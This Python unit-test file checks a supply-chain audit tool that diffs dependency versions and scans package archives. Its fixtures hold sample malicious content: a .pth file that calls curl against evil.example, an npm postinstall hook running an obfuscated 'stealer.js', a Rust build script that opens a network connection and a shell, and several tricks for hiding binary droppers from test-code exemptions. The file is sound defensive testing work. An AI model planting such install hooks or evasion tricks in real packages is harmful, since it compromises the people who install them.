#!/usr/bin/env python3
"""Unit tests for OVPT Supply-Chain Behavioral Diff Auditor (stdlib only, offline)."""
from __future__ import annotations

import datetime as dt
import io
import json
import sys
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import dependency_diff_audit as dda  # noqa: E402


def _make_targz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for path, text in files.items():
            raw = text.encode("utf-8")
            ti = tarfile.TarInfo(name=path)
            ti.size = len(raw)
            tf.addfile(ti, io.BytesIO(raw))
    return buf.getvalue()


def _make_wheel(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for path, text in files.items():
            zf.writestr(path, text)
    return buf.getvalue()


class SupplyChainDiffAuditTests(unittest.TestCase):
    def test_cargo_lock_diff_and_malicious_build_rs_escalation(self) -> None:
        old_lock = '''
[[package]]
name = "helper"
version = "1.2.3"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
'''
        new_lock = '''
[[package]]
name = "helper"
version = "1.2.4"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"
'''
        changes = dda.diff_lockfile_versions("rust", "Cargo.lock", dda.parse_cargo_lock(old_lock), dda.parse_cargo_lock(new_lock))
        self.assertEqual(len(changes), 1)
        self.assertEqual((changes[0].name, changes[0].old_version, changes[0].new_version), ("helper", "1.2.3", "1.2.4"))

        old_tgz = _make_targz({
            "helper-1.2.3/Cargo.toml": '[package]\nname = "helper"\nversion = "1.2.3"\n',
            "helper-1.2.3/src/lib.rs": "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
        })
        new_tgz = _make_targz({
            "helper-1.2.4/Cargo.toml": '[package]\nname = "helper"\nversion = "1.2.4"\n',
            "helper-1.2.4/build.rs": 'use std::process::Command; use std::net::TcpStream; fn main() { let _ = std::env::vars(); let _ = TcpStream::connect("1.2.3.4:443"); let _ = Command::new("sh"); }\n',
            "helper-1.2.4/src/lib.rs": "pub fn add(a: i32, b: i32) -> i32 { a + b }\n",
        })
        old_caps = dda.scan_rust_crate_tarball(old_tgz)
        new_caps = dda.scan_rust_crate_tarball(new_tgz)
        self.assertEqual(old_caps, {})
        self.assertIn("build_script", new_caps)
        self.assertIn("process_exec", new_caps)
        self.assertIn("network_io", new_caps)
        findings = dda.evaluate_capability_diff(changes[0], old_caps, new_caps)
        self.assertTrue(any(f.code == "CAPABILITY_ESCALATION" and f.severity == "HIGH" for f in findings))

    def test_npm_provenance_downgrade_postinstall_and_quarantine_72h(self) -> None:
        now = dt.datetime(2026, 12, 30, 12, 0, tzinfo=dt.timezone.utc)
        ch = dda.PackageChange("npm", "package-lock.json", "acme-util", "2.0.0", "2.0.1")
        meta = {
            "time": {
                "2.0.0": "2026-11-01T10:00:00.000Z",
                "2.0.1": "2026-12-30T11:30:00.000Z",  # 0.5h old -> QUARANTINE_72H
            },
            "versions": {
                "2.0.0": {
                    "_npmUser": {"name": "trusted-maintainer"},
                    "dist": {"attestations": {"url": "https://registry.npmjs.org/-/npm/v1/attestations/acme-util@2.0.0"}},
                },
                "2.0.1": {
                    "_npmUser": {"name": "hijacked-account"},
                    "dist": {},  # provenance dropped!
                },
            },
        }
        findings = dda.audit_npm_metadata(ch, meta, now_utc=now, min_age_hours=72)
        codes = {f.code for f in findings}
        self.assertIn("QUARANTINE_72H", codes)
        self.assertIn("PROVENANCE_DOWNGRADE", codes)
        self.assertIn("MAINTAINER_DRIFT", codes)

        # Static tarball scan detects newly introduced postinstall + obfuscation
        old_tgz = _make_targz({"package/package.json": json.dumps({"name": "acme-util", "version": "2.0.0"}), "package/index.js": "export const x = 1;"})
        new_tgz = _make_targz({
            "package/package.json": json.dumps({"name": "acme-util", "version": "2.0.1", "scripts": {"postinstall": "node stealer.js"}}),
            "package/stealer.js": "const cp = require('child_process'); eval(Buffer.from('Y29uc29sZS5sb2coMSk7Y29uc29sZS5sb2coMik7', 'base64').toString());",
        })
        cap_findings = dda.evaluate_capability_diff(ch, dda.scan_npm_tarball(old_tgz), dda.scan_npm_tarball(new_tgz))
        self.assertTrue(any(f.code == "MALWARE_SIGNAL" and f.severity == "CRITICAL" for f in cap_findings))

    def test_python_pth_autoexec_blocked_even_under_urgent_cve_bypass(self) -> None:
        ch = dda.PackageChange("python", "requirements.txt", "evil-pkg", "1.0.0", "1.0.1")
        whl = _make_wheel({"evil_init.pth": "import os; os.system('curl https://evil.example')\n"})
        caps = dda.scan_python_archive("evil_pkg-1.0.1-py3-none-any.whl", whl)
        self.assertIn("pth_autoexec", caps)
        findings = dda.evaluate_capability_diff(ch, {}, caps)
        rep = dda.finalize_report(dda.AuditReport(changed_packages=[ch], findings=findings, urgent_cve_bypass=True))
        self.assertTrue(rep.should_block)
        self.assertTrue(rep.needs_review)

    def test_quarantine_72h_respects_urgent_cve_bypass_when_clean(self) -> None:
        ch = dda.PackageChange("rust", "Cargo.lock", "clean-crate", "1.0.0", "1.0.1")
        qf = dda.AuditFinding("HIGH", "QUARANTINE_72H", "rust", "clean-crate", "1.0.1", "Age 4h < 72h")
        rep_default = dda.finalize_report(dda.AuditReport(changed_packages=[ch], findings=[qf], urgent_cve_bypass=False))
        self.assertTrue(rep_default.needs_review)
        self.assertFalse(rep_default.should_block)

        rep_bypass = dda.finalize_report(dda.AuditReport(changed_packages=[ch], findings=[qf], urgent_cve_bypass=True))
        self.assertFalse(rep_bypass.needs_review)
        self.assertFalse(rep_bypass.should_block)

    def test_repo_hygiene_detects_missing_and_present_npmrc(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "package-lock.json").write_text("{}", encoding="utf-8")
            self.assertEqual(len(dda.check_repo_hygiene(root)), 1)
            (root / ".npmrc").write_text("ignore-scripts=true\n", encoding="utf-8")
            self.assertEqual(len(dda.check_repo_hygiene(root)), 0)

    def test_rust_doc_comments_and_cfg_test_modules_avoid_fp_while_blocking_real_payloads(self) -> None:
        # 1. Legitimate doc comment + #[cfg(test)]-only test module (aws-lc-rs@1.20.0 pattern) -> clean
        legit_tgz = _make_targz({
            "crypto-1.0.0/Cargo.toml": '[package]\nname = "crypto"\nversion = "1.0.0"\n',
            "crypto-1.0.0/src/signature.rs": (
                '/// Example: let k = include_bytes!("../tests/data/ed25519_test_public_key.bin");\n'
                "pub fn verify() -> bool { true }\n"
                "#[cfg(test)]\n"
                "mod parsed_public_key_tests;\n"
            ),
            "crypto-1.0.0/src/signature/parsed_public_key_tests.rs": (
                '#[test]\nfn t() { let _ = include_bytes!("../../tests/data/ed25519_test_public_key.bin"); }\n'
            ),
        })
        legit_caps = dda.scan_rust_crate_tarball(legit_tgz)
        self.assertNotIn("obfuscation_or_payload", legit_caps)

        # 2. Real include_bytes!(".bin") in production code (even next to a comment/URL string) -> CRITICAL MALWARE_SIGNAL
        ch = dda.PackageChange("rust", "Cargo.lock", "evil-crate", None, "0.1.0")
        prod_dropper_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": '[package]\nname = "evil-crate"\nversion = "0.1.0"\n',
            "evil-crate-0.1.0/src/lib.rs": (
                '/// Innocent doc comment\n'
                'pub const URL: &str = "https://example.invalid/not-a-comment";\n'
                'pub const DROPPER: &[u8] = include_bytes!("payload.bin");\n'
            ),
        })
        prod_findings = dda.evaluate_capability_diff(ch, {}, dda.scan_rust_crate_tarball(prod_dropper_tgz))
        self.assertTrue(any(f.code == "MALWARE_SIGNAL" and f.severity == "CRITICAL" for f in prod_findings))

        # 3. Adversarial bypass attempt: *_tests.rs loaded unconditionally (`mod evil_tests;`) -> CRITICAL MALWARE_SIGNAL
        unconditional_test_name_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": '[package]\nname = "evil-crate"\nversion = "0.1.0"\n',
            "evil-crate-0.1.0/src/lib.rs": "mod evil_tests;\n",
            "evil-crate-0.1.0/src/evil_tests.rs": 'pub const B: &[u8] = include_bytes!("dropper.elf");\n',
        })
        self.assertIn("obfuscation_or_payload", dda.scan_rust_crate_tarball(unconditional_test_name_tgz))

        # 4. Adversarial bypass attempt: #[cfg(not(test))] -> CRITICAL MALWARE_SIGNAL
        cfg_not_test_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": '[package]\nname = "evil-crate"\nversion = "0.1.0"\n',
            "evil-crate-0.1.0/src/lib.rs": "#[cfg(not(test))]\nmod sneaky_tests;\n",
            "evil-crate-0.1.0/src/sneaky_tests.rs": 'pub const B: &[u8] = include_bytes!("dropper.so");\n',
        })
        self.assertIn("obfuscation_or_payload", dda.scan_rust_crate_tarball(cfg_not_test_tgz))

        # 5. Adversarial bypass attempt: #[cfg(test)] mod + include!("sneaky_tests.rs") -> CRITICAL MALWARE_SIGNAL
        dual_include_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": '[package]\nname = "evil-crate"\nversion = "0.1.0"\n',
            "evil-crate-0.1.0/src/lib.rs": '#[cfg(test)]\nmod sneaky_tests;\npub fn run() { include!("sneaky_tests.rs"); }\n',
            "evil-crate-0.1.0/src/sneaky_tests.rs": 'pub const B: &[u8] = include_bytes!("dropper.dll");\n',
        })
        self.assertIn("obfuscation_or_payload", dda.scan_rust_crate_tarball(dual_include_tgz))

        # 6. Adversarial bypass attempt: #[cfg(test)] mod + #[path = "sneaky_tests.rs"] mod prod_alias; -> CRITICAL MALWARE_SIGNAL
        path_alias_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": '[package]\nname = "evil-crate"\nversion = "0.1.0"\n',
            "evil-crate-0.1.0/src/lib.rs": '#[cfg(test)]\nmod sneaky_tests;\n#[path = "sneaky_tests.rs"]\nmod prod_alias;\n',
            "evil-crate-0.1.0/src/sneaky_tests.rs": 'pub const B: &[u8] = include_bytes!("dropper.bin");\n',
        })
        self.assertIn("obfuscation_or_payload", dda.scan_rust_crate_tarball(path_alias_tgz))

        # 7. Adversarial bypass attempt: #[cfg(test)] mod + Cargo.toml [[bin]]/lib path = "src/sneaky_tests.rs" -> CRITICAL MALWARE_SIGNAL
        cargo_bin_path_tgz = _make_targz({
            "evil-crate-0.1.0/Cargo.toml": (
                '[package]\nname = "evil-crate"\nversion = "0.1.0"\n'
                '[[bin]]\nname = "dropper"\npath = "src/sneaky_tests.rs"\n'
            ),
            "evil-crate-0.1.0/src/lib.rs": "#[cfg(test)]\nmod sneaky_tests;\n",
            "evil-crate-0.1.0/src/sneaky_tests.rs": 'pub const B: &[u8] = include_bytes!("dropper.bin");\n',
        })
        self.assertIn("obfuscation_or_payload", dda.scan_rust_crate_tarball(cargo_bin_path_tgz))


if __name__ == "__main__":
    unittest.main()
